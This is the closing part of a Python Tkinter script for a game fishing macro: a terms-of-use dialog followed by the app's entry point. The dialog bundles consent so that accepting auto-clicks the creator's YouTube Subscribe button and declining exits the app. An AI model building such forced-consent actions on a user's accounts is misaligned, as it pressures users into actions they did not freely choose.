  • Auto-clicks Subscribe button to support the creator
  • Closes browser tab automatically

═════════════════════════════════════════════════════

ACCEPT: Agree to terms & continue (auto-subscribes)
DECLINE: Exit application

Creator: AsphaltCake (@AsphaltCake on YouTube)"""
    
    # Show messagebox with Yes/No
    result = messagebox.askyesno(
        "Terms of Use - EdgyGpo Fishing Macro",
        message,
        icon='info'
    )
    
    temp_root.destroy()
    return result


def main():
    # Create and run the app
    root = tk.Tk()
    app = FishingMacroGUI(root)
    root.mainloop()


if __name__ == "__main__":
    main()
